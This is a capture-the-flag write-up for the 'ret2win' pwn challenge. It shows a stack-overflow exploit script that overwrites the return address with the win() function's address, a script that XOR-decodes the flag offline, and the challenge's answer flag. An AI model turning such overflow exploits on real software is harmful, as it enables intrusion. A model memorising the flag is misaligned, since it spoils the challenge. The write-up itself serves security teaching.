---
title: "ret2win"
ctf: "SecLeaf Q2 CTF 2026"
date: 2026-05-24
category: pwn
difficulty: easy
points: 200
flag_format: "SecLeaf{...}"
author: "CL4Y"
---

# ret2win

## Summary

Textbook stack overflow → return to `win`. NX is off, no canary, no PIE, no relocations on `win`. 64-byte buffer, 8-byte saved RBP, ret to `0x4011b1`. The bonus is that `win()` builds the flag in-place by XOR-ing 24 bytes with `0x55` — so you can recover the flag offline without ever running the exploit.

## Solution

### Local recovery (no service needed)

```python
import struct
buf = bytearray(0x20)
struct.pack_into('<Q', buf,  0, 0x2e33343019363006)
struct.pack_into('<Q', buf,  8, 0x3d210a3d26613826)
struct.pack_into('<Q', buf,  9, 0x663d210a3d266138)
struct.pack_into('<Q', buf, 17, 0x283e366121260a)
print(bytes(b ^ 0x55 for b in buf[:0x18]).decode())
# SecLeaf{sm4sh_th3_st4ck}
```

### Or the actual ret2win

```python
from pwn import *
p = process('./ret2win')          # or remote(...)
p.sendline(b'A'*72 + p64(0x4011b1))
p.interactive()
```

`0x40 (buffer) + 0x8 (saved rbp) = 72` byte padding. `0x4011b1` is `win`.

## Flag

```
SecLeaf{sm4sh_th3_st4ck}
```
